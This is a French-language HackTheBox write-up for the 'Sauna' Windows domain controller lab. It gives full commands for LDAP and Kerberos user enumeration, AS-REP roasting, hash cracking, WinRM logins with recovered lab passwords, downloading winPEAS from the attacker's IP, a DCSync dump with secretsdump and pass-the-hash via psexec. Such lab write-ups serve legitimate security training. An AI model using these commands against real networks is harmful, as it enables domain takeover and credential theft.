---
description: >-
  Sauna HackTheBox Easy Windows machine writeup covering SMB enumeration and privilege escalation, with practical commands, foothold analysis, and privilege escalation notes.
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Sauna HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/229" %}

{% hint style="warning" %}
**Skills**:

* Information Leakage
* Ldap Enumeration
* Kerberos User Enumeration - Kerbrute
* ASRepRoast Attack (GetNPUsers)
* Cracking Hashes
* System Enumeration - WinPEAS
* AutoLogon Credentials
* BloodHound - SharpHound.ps1
* DCSync Attack - Secretsdump \[Privilege Escalation]
* PassTheHash
{% endhint %}

## Reconnaissance: <a href="#reconnaissance" id="reconnaissance"></a>

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (1585).png" alt=""><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (2107).png" alt=""><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.10.175 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (1586).png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractport :**\
Utilisation de la fonction extractport pour afficher de manière synthétique les ports ouverts et les copier dans le presse-papiers.

<figure><img src="../../../.gitbook/assets/image (1587).png" alt=""><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap :**\
Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p53,80,88,135,139,389,445,464,593,636,3268,3269,5985,9389,49668,49675,49676,49677,49736,49802 10.10.10.175 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (1588).png" alt=""><figcaption></figcaption></figure>

## **Énumération et Exploitation:**

### **Reconnaissance SMB:**

Utilisation de CrackMapExec pour identifier le système d'exploitation

```bash
crackmapexec smb 10.10.10.175
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1589).png" alt=""><figcaption></figcaption></figure></div>

Pour résoudre les noms de domaine en adresses IP via DNS, on insère dans le fichier `/etc/hosts` le nom de domaine associé à son adresse IP.<br>

<figure><img src="../../../.gitbook/assets/image (1590).png" alt=""><figcaption></figcaption></figure>

#### Exploration des partages SMB sur le réseau pour identifier les ressources partagées mais aucun resultat.

```bash
crackmapexec smb 10.10.10.175 --shares
```

<figure><img src="../../../.gitbook/assets/image (1591).png" alt=""><figcaption></figcaption></figure>

```bash
smbmap -H 10.10.10.175 -u 'null'
```

<figure><img src="../../../.gitbook/assets/image (1592).png" alt=""><figcaption></figcaption></figure>

```bash
smbclient -L 10.10.10.175 -N
```

<figure><img src="../../../.gitbook/assets/image (1593).png" alt=""><figcaption></figcaption></figure>

### **Reconnaissance RPC:**

Utilisation de rpcclient pour interagir avec les services RPC et collecter des informations sur les ressources

```bash
rpcclient -U "" 10.10.10.175 -N
enumdomusers
```

<figure><img src="../../../.gitbook/assets/image (1594).png" alt=""><figcaption></figcaption></figure>

### **Reconnaissance LDAP:**

{% embed url="https://book.hacktricks.xyz/network-services-pentesting/pentesting-ldap#ldapsearch" %}

#### Analyse des informations LDAP pour obtenir des détails sur la structure du domaine et les utilisateurs.

```bash
ldapsearch -x -H ldap://10.10.10.175 -s base namingcontexts
```

<figure><img src="../../../.gitbook/assets/image (1595).png" alt=""><figcaption></figcaption></figure>

**Analyse des Informations LDAP**

Analyse des détails sur la structure du domaine et les utilisateurs.

```bash
ldapsearch -x -H ldap://10.10.10.175 -b 'DC=EGOTISTICAL-BANK,DC=LOCAL
```

**Filtrage des Utilisateurs LDAP**

Filtrage pour obtenir seulement les utilisateurs LDAP.

```bash
ldapsearch -x -H ldap://10.10.10.175 -b 'DC=EGOTISTICAL-BANK,DC=LOCAL' | grep "dn: CN=" | sed 's/dn: CN=//;s/,DC=EGOTISTICAL-BANK,DC=LOCAL//'
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1596).png" alt=""><figcaption></figcaption></figure></div>

### Énumération des Utilisateurs:

<figure><img src="../../../.gitbook/assets/image (1597).png" alt=""><figcaption></figcaption></figure>

#### Création d'un fichier `users.txt` contenant des noms d'utilisateurs potentiels.

```
hugosmith
h.smith 
hugo.smith
hsmith

fergussmith
f.smith 
fergus.smith 
fsmith

hugobear
h.bear
hugo.bear
hbear

stevenkerb
s.kerb
steven.kerb
skerb

shauncoins
s.coins
shaun.coins
scoins

bowietaylor
b.taylor
bowie.taylor
btaylor

sophiedriver
s.driver
sophie.driver
sdriver
```

### **Énumération des Utilisateurs via Kerberos**

Utilisation de `kerbrute` pour énumérer les utilisateurs valides.

```bash
./kerbrute userenum -d egotistical-bank.local --dc 10.10.10.175 users.txt
```

<figure><img src="../../../.gitbook/assets/image (1600).png" alt=""><figcaption></figcaption></figure>

### **Énumération des Utilisateurs via Impacket**

Utilisation de `impacket-GetNPUsers` pour énumérer les utilisateurs valides sans mot de passe.

```bash
impacket-GetNPUsers egotistical-bank.local/ -no-pass -usersfile users.txt
```

<figure><img src="../../../.gitbook/assets/image (1601).png" alt=""><figcaption></figcaption></figure>

### Attaque par Force Brute:

Utilisation de John pour cracker le hash récupéré.

<pre class="language-bash"><code class="lang-bash"><strong>john --wordlist=/usr/share/wordlists/rockyou.txt hash
</strong></code></pre>

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1602).png" alt=""><figcaption></figcaption></figure></div>

#### Connexion et Contrôle à Distance

Utilisation de WinRM pour se connecter à distance.

```bash
crackmapexec smb 10.10.10.175 -u 'fsmith' -p 'Thestrokes23'
```

#### Effectivement, cela fonctionne, mais sans le pwned, il n'est pas possible de se connecter via WinRM.

<figure><img src="../../../.gitbook/assets/image (1603).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1604).png" alt=""><figcaption></figcaption></figure>

Dans cet exemple, la connexion est possible parce que l'utilisateur _fsmith_ est membre du groupe \*Remote Management Users

```bash
crackmapexec winrm 10.10.10.175 -u 'fsmith' -p 'Thestrokes23'
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1605).png" alt=""><figcaption></figcaption></figure></div>

#### **Connexion avec Evil-WinRM**

Utilisation de Evil-WinRM pour une connexion interactive via WinRM.

```bash
evil-winrm -i 10.10.10.175 -u 'fsmith' -p 'Thestrokes23'
```

<figure><img src="../../../.gitbook/assets/image (1584).png" alt=""><figcaption></figcaption></figure>

## Élévation de privilége:

#### **Vérification des Privilèges Spéciaux:**

Utilisation de `whoami /priv` pour vérifier les privilèges spéciaux.

<figure><img src="../../../.gitbook/assets/image (2108).png" alt=""><figcaption></figcaption></figure>

#### **Recherche de Nouveaux Utilisateurs**

Utilisation de `net user` pour rechercher de nouveaux utilisateurs.

<figure><img src="../../../.gitbook/assets/image (2109).png" alt=""><figcaption></figcaption></figure>

**Recherche de Credentials pour l'Utilisateur "svc\_loanmgr"**

### **Reconnaissance avec** winPEAS.exe

{% embed url="https://github.com/carlospolop/PEASS-ng/releases/tag/20220717" %}

Téléchargement et exécution de l'outil de reconnaissance winPEAS

```bash
Invoke-WebRequest -Uri "http://10.10.14.4:445/winPEASx64.exe" -OutFile "winPEAS.exe"
.\winPEAS.exe
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2110).png" alt=""><figcaption></figcaption></figure></div>

<figure><img src="../../../.gitbook/assets/image (2111).png" alt=""><figcaption></figcaption></figure>

### Validation des identifiants trouvés avec crackmapexec :

Les identifiants de connexion automatique pour l'utilisateur `svc_loanmgr` ont été trouvés, avec le mot de passe

<figure><img src="../../../.gitbook/assets/image (2112).png" alt=""><figcaption></figcaption></figure>

#### Utilisation de crackmapexec pour valider que le mot de passe est correct.

```bash
crackmapexec winrm 10.10.10.175 -u 'svc_loanmgr' -p 'Moneymakestheworldgoround!'
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2115).png" alt=""><figcaption></figcaption></figure></div>

### Connexion avec les identifiants "svc\_loanmgr" :

```bash
evil-winrm -i 10.10.10.175 -u 'svc_loanmgr' -p 'Moneymakestheworldgoround!'
```

<figure><img src="../../../.gitbook/assets/image (2116).png" alt=""><figcaption></figcaption></figure>

## Énumération du Domaine avec Bloodhound :

<details>

<summary>Installation Bloodhound:</summary>

```bash
apt install neo4j bloodhound
neo4j console &> /dev/null & disown
lsof -i:7474
```

#### Connexion à Bloodhound avec les identifiants neo4j:neo4j.

<img src="../../../.gitbook/assets/image (2117).png" alt="" data-size="original">

#### Lancement de Bloodhound.

```bash
bloodhound &> /dev/null & disown
```

<img src="../../../.gitbook/assets/image (2118).png" alt="" data-size="original">

</details>

### Collecte d'informations avec SharpHound.ps1 :

{% embed url="https://github.com/puckiestyle/powershell/blob/master/SharpHound.ps1" %}

<figure><img src="../../../.gitbook/assets/image (2119).png" alt=""><figcaption></figcaption></figure>

### Transfert des données collectées vers Linux et importation dans Bloodhound

#### Création d'un fichier .zip avec les résultats de la collecte.

```bash
Import-Module .\sharhound.ps1
Invoke-BloodHound -CollectionMethod All
```

#### Téléchargement du fichier zip depuis la machine Windows vers Linux.

```powershell
download PS C:\windows\temp\privesc\file.zip file.zip
```

#### Importation du fichier zip dans Bloodhound.

<figure><img src="../../../.gitbook/assets/image (1578).png" alt=""><figcaption></figcaption></figure>

### Analyse et Exploitation:

#### Filtrage pour le chemin le plus court vers l'administration

<figure><img src="../../../.gitbook/assets/image (1579).png" alt=""><figcaption></figcaption></figure>

#### L'outil indique la possibilité d'effectuer une attaque DCsync.

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1580).png" alt=""><figcaption></figcaption></figure></div>

## Vulnerability DCSync Attack:

{% embed url="https://book.hacktricks.xyz/windows-hardening/active-directory-methodology/dcsync" %}

#### Utilisation de secretsdump pour obtenir le hash NT de l'utilisateur administrateur.

```bash
impacket-secretsdump EGOTISTICAL-BANK.LOCAL/svc_loanmgr@10.10.10.175
```

<figure><img src="../../../.gitbook/assets/image (1581).png" alt=""><figcaption></figcaption></figure>

#### Utilisation de psexec pour exécuter une cmd en tant qu'administrateur en utilisant le hash NT.

```bash
impacket-psexec EGOTISTICAL-BANK.LOCAL/Administrator@10.10.10.175 cmd.exe -hashes :823452073d75b9d1cf70ebdf86c7f98e
```

<figure><img src="../../../.gitbook/assets/image (1582).png" alt=""><figcaption></figcaption></figure>

### Flag finale :)

<figure><img src="../../../.gitbook/assets/image (1583).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1412).png" alt="" width="563"><figcaption></figcaption></figure>
